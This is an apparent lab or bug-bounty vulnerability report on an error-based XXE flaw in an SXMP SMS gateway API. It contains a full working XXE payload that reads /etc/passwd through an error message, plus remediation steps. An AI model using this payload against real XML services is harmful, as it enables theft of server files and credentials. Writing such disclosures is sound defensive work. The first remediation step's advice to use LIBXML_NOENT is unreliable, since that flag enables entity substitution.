## Title
XXE via SXMP SMS API — File Read via Error-Based Reflection (operatorId)

## Description
**Affected URL:** https://sms.pwnedbox.site/index.php

The CloudSMS gateway exposes an SXMP XML-based API endpoint that
accepts SMS delivery requests as text/xml. The XML parser processes
external entity declarations without restriction. By injecting a
DOCTYPE with an external entity referencing a local file, an attacker
can read arbitrary server files.

In this case, the file contents are reflected inside an XML error
message rather than a success response — an error-based XXE variant.
When the external entity value is placed in the <operatorId> field
(which expects an integer), the parser expands the entity first, then
the application throws a type conversion error that includes the full
file contents in the error message attribute, exposing them in the
response.

## Steps to Reproduce
1. Log in to CloudSMS at https://sms.pwnedbox.site/ and use the
   Send Message form to compose any SMS. Intercept the POST request
   to /index.php in Burp Suite.
   Normal request body (SXMP format):
   <?xml version="1.0" encoding="ISO-8859-1"?>
   <operation type="deliver">
     <account username="sxmp_user" password="key"/>
     <deliverRequest referenceId="REF...">
       <operatorId>40404</operatorId>
       <sourceAddress type="network">40404</sourceAddress>
       <destinationAddress type="international">+1555012345</destinationAddress>
       <text encoding="ISO-8859-1">Your verification code is 847291</text>
     </deliverRequest>
   </operation>
2. Send the intercepted request to Repeater.
3. Replace the body with the following XXE payload:
   <?xml version="1.0" encoding="ISO-8859-1"?>
   <!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
   <operation type="deliver">
     <account username="sxmp_user" password="key"/>
     <deliverRequest referenceId="REF179618555267">
       <operatorId>&payload;</operatorId>
       <sourceAddress type="network">&payload;</sourceAddress>
       <destinationAddress type="international">&payload;</destinationAddress>
       <text encoding="ISO-8859-1">&payload;</text>
     </deliverRequest>
   </operation>
4. Send the request. The response returns an XML error reflecting the
   full contents of /etc/passwd inside the error message attribute:
   <error code="1010" message="Unable to convert [root:x:0:0:...
   full /etc/passwd contents...] to an integer for [operatorId]"/>

## POC (Proof of Concept)
<img width="1907" height="1027" alt="a" src="https://github.com/user-attachments/assets/87017974-882d-455e-ae4c-6e8c51ba7d53" />
<img width="1920" height="1020" alt="b" src="https://github.com/user-attachments/assets/d010b8bd-2c88-4c68-a33a-2fdfdabf7189" />


## Impact
An unauthenticated or authenticated attacker can read arbitrary local
files from the server via error-based XXE. The full /etc/passwd was
exfiltrated through the XML error message without needing a success
response. This technique can be extended to read application config,
credentials, and private keys stored on the server.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags or equivalent for the
   parser in use.
2. Disable DOCTYPE declarations entirely if not required by
   the SXMP protocol implementation.
3. Suppress verbose error messages — never reflect raw field
   values in error responses, as this enables error-based
   data exfiltration even when success responses are sanitized.
